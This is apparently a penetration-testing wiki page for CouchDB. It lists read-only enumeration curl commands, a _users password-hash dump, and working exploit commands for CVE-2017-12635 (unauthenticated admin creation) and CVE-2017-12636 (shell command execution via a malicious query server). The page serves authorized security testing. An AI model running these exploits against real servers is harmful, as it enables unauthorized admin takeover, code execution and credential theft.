---
service: couchdb
title: CouchDB
ports: 5984, 6984
aliases: couch, apache-couchdb
---

# CouchDB — quick wins

**When you see it:** 5984/tcp open and `curl http://H:5984/` returns a `{"couchdb":"Welcome"...}`
banner → unauthenticated read of at least the root. The dispatcher probes
**five endpoints independently** (`/`, `/_all_dbs`, `/_users/_all_docs`,
`/_config`, `/_membership`, `/_node/_local/_config`) and will fire a HIT on
any one of them that returns 200 without creds — do **not** call this "admin
party" without checking an admin-only write. A `401` on `/` tells you auth
is enforced for *that* endpoint; the others may still be reachable or not,
read each saved artifact independently. If you have creds, rerun with
`ENUM_USER=<u> ENUM_PASS=<p>` — the dispatcher attaches them to every
request.

> Authorized testing only. Triage is read-only; steps marked ✏️ write to the target — get
> sign-off before creating users or triggering query servers.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-couchdb.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-couchdb.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `5984, 6984`.
- Environment gates grepped from the dispatcher source:
  - `ENUM_PASS`
  - `ENUM_USER`

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `curl`

### Phase catalog

- **1 / discovery** — CouchDB endpoint discovery
- **2 / enumeration** — Admin/DB exposure checks

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- No real-daemon or mock-listener sweep row for this dispatcher in v17–v19 or v5/v6. See `aranumtoolkit/network/dispatcher_validation.json` for the cumulative registry snapshot.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
curl -s http://H:5984/                    # banner + version; 401 = auth enforced
curl -s http://H:5984/_all_dbs            # list all databases
curl -s http://H:5984/_membership         # cluster node names (useful for CVE-2017-12636)
curl -s http://H:5984/_node/_local/_config/admins   # admin accounts (empty = admin party)
nmap -sV --script couchdb-databases,couchdb-stats -p 5984 H
```

## Quick wins

### Enumerate databases and documents (admin party / unauth)
```sh
curl -s http://H:5984/_all_dbs
curl -s http://H:5984/<DBNAME>/_all_docs?include_docs=true
curl -s http://H:5984/<DBNAME>/<DOC_ID>
```
*Why:* in admin party mode every endpoint is open; `_all_docs?include_docs=true` returns
all document payloads in one request. Target `_users` for credential hashes, application
DBs for secrets.

### Dump _users database
```sh
curl -s http://H:5984/_users/_all_docs?include_docs=true | python3 -m json.tool
```
*Why:* `_users` stores all CouchDB user records including PBKDF2 or SHA-1 password hashes
that can be cracked offline.

### CVE-2017-12635 — create admin user without credentials ✏️
*Affects CouchDB 1.x before 1.7.0 and 2.x before 2.1.1 (i.e. 1.0–1.6.x, 2.0.x,
and 2.1.0). Erlang and JavaScript JSON parsers handle duplicate keys
differently; the second `roles` array (which is empty) is what Erlang sees,
but the JavaScript layer sees the first array containing `"_admin"`. The
dispatcher's own `_cve-2017-12635_signal.txt` is a **version-only** signal
— it does not test that `/_users` is reachable, so confirm that endpoint
independently before escalating.*
```sh
curl -s -X PUT \
  -H 'Content-Type: application/json' \
  -d '{"type":"user","name":"pwn","roles":["_admin"],"roles":[],"password":"pwn123"}' \
  http://H:5984/_users/org.couchdb.user:pwn
# confirm admin access:
curl -s http://pwn:pwn123@H:5984/_all_dbs
```
*Why:* unauthenticated privilege escalation to CouchDB admin — no existing creds required.
Combine with CVE-2017-12636 below for OS-level RCE.

### CVE-2017-12636 — OS command execution via query server ✏️
*Affects CouchDB < 1.7.1 and < 2.1.1. Requires admin access (use CVE-2017-12635 first).*
```sh
NODE=$(curl -s http://pwn:pwn123@H:5984/_membership | python3 -c \
  "import sys,json; print(json.load(sys.stdin)['all_nodes'][0])")

# 1. Register a malicious query server
curl -s -X PUT \
  "http://pwn:pwn123@H:5984/_node/${NODE}/_config/query_servers/cmd" \
  -H 'Content-Type: application/json' \
  -d '"/bin/bash -c \"id > /tmp/rce.txt\""'

# 2. Create a temp DB and design document to trigger the query server
curl -s -X PUT http://pwn:pwn123@H:5984/rcedb
curl -s -X PUT http://pwn:pwn123@H:5984/rcedb/doc1 \
  -H 'Content-Type: application/json' -d '{"_id":"doc1"}'
curl -s -X PUT http://pwn:pwn123@H:5984/rcedb/_design/rce \
  -H 'Content-Type: application/json' \
  -d '{"language":"cmd","views":{"run":{"map":"x"}}}'

# 3. Trigger execution
curl -s http://pwn:pwn123@H:5984/rcedb/_design/rce/_view/run

# 4. Clean up: delete the DB and query server entry after confirming RCE
```
*Why:* CouchDB executes the query server binary to process map/reduce views; injecting a
shell command runs as the `couchdb` OS user.

## aranum helpers
- `aranumtoolkit/network/enum-couchdb.sh` — HTTP probe only; the dispatcher
  is **unconditionally read-only** (the advertised `--write` flag is a
  common-arg wrapper and reaches no PUT branch here). Per-target artifacts
  in `${ip}_${port}/`:
  - `welcome.json`                      — `/` banner (version parsed)
  - `_all_dbs.json`                     — written only when the GET returns 200
  - `_users_all_docs.json`              — written only when the GET returns 200
  - `_config.json`                      — written only when the GET returns 200
  - `_membership.json`                  — written only when the GET returns 200
  - `_node_local_config.json`           — written only when the GET returns 200
  - `_cve-2017-12635_signal.txt`        — written when the parsed version
    matches 1.0–1.6.x, 2.0.x, or 2.1.0 (**version-only** — does not check
    `/_users` reachability)
  If `ENUM_USER` and `ENUM_PASS` are both set the dispatcher sends them as
  basic auth with every request — use this to turn a 401 run into an
  authenticated enumeration without re-launching.

CouchDB probing is all curl — the dispatcher skips with a dependency line if curl is not installed and leaves `/_all_dbs` unqueried.


## Gotchas
- A `401` on `/` establishes authentication only for that endpoint; review
  every endpoint result independently, and rerun with
  `ENUM_USER`/`ENUM_PASS` when credentials are available. CVE-2017-12635
  still works against the `/_users` endpoint even when the root returns 401.
- The dispatcher's UNAUTH hit (any 200 from the five probed endpoints)
  proves **endpoint exposure**, not full administrative privilege — no
  admin-only write is attempted. Treat it as a lead and confirm with a
  targeted follow-up before claiming "admin party".
- For CouchDB 3.x, separately assess **CVE-2022-24706** via TCP 4369/epmd
  and the default Erlang cookie; `enum-couchdb.sh` names this in `_hints.txt`
  but does **not** probe it.
- CouchDB 2.x moved `_config` under `/_node/<node-name>/` — the legacy `/_config/` path
  returns 404 on 2.x targets; use `_membership` to get the node name first.
- CVE-2017-12636 requires the `local.ini` to be writable by the couchdb process; if not,
  the PUT returns `{"error":"badmatch",...}`.
- HTTPS (6984) is sometimes the only exposed port — add `-k` to curl if the cert is
  self-signed.

## Sources
- HackTricks `5984-pentesting-couchdb` (ivanversluis/pentest-hacktricks mirror);
  CVE-2017-12635 write-up (justi.cz); CVE-2017-12636 (vulhub/vulhub + EDB-44913);
  0xdf HTB Canape write-up.

<!-- rev10:capabilities:start -->
<!-- synced from enum-couchdb.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--port`
- `--targets`
- `--timeout`
- `--write`

### External tools used

`curl`, `host`

### CVEs / KB references

- [CVE-2017-12635](https://nvd.nist.gov/vuln/detail/CVE-2017-12635)
- [CVE-2017-12636](https://nvd.nist.gov/vuln/detail/CVE-2017-12636)
- [CVE-2022-24706](https://nvd.nist.gov/vuln/detail/CVE-2022-24706)

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.27)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-couchdb.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `couchdb:3`

**Wire-protocol surface:** couchdb:3 serves the HTTP API on 5984/tcp with admin credentials wired for probe compatibility.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `0.23s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

